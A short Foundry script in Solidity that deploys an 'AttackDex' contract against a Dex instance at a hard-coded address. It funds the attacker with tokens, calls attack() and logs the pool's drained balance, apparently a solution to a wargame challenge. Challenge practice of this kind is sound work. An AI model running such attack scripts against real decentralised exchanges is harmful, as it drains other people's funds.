//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script, console} from "forge-std/Script.sol";
import {AttackDex} from "../src/AttackDex.sol";
import {Dex, SwappableToken} from "../src/Dex.sol";

contract AttackDexScript is Script {
    address constant INSTANCE = 0x73C1ee2f00f3BcdA8fe22Feea53e0858463c8a4D;

    function run() external {
        Dex dex = Dex(INSTANCE);
        SwappableToken token1 = SwappableToken(dex.token1());
        SwappableToken token2 = SwappableToken(dex.token2());

        vm.startBroadcast();
        AttackDex aDex = new AttackDex(token1, token2, dex);

        require(token1.transfer(address(aDex), 10), "token1 transfer failed");
        require(token2.transfer(address(aDex), 10), "token2 transfer failed");

        aDex.attack();
        vm.stopBroadcast();

        console.log("Dex token1:", token1.balanceOf(INSTANCE));
    }
}
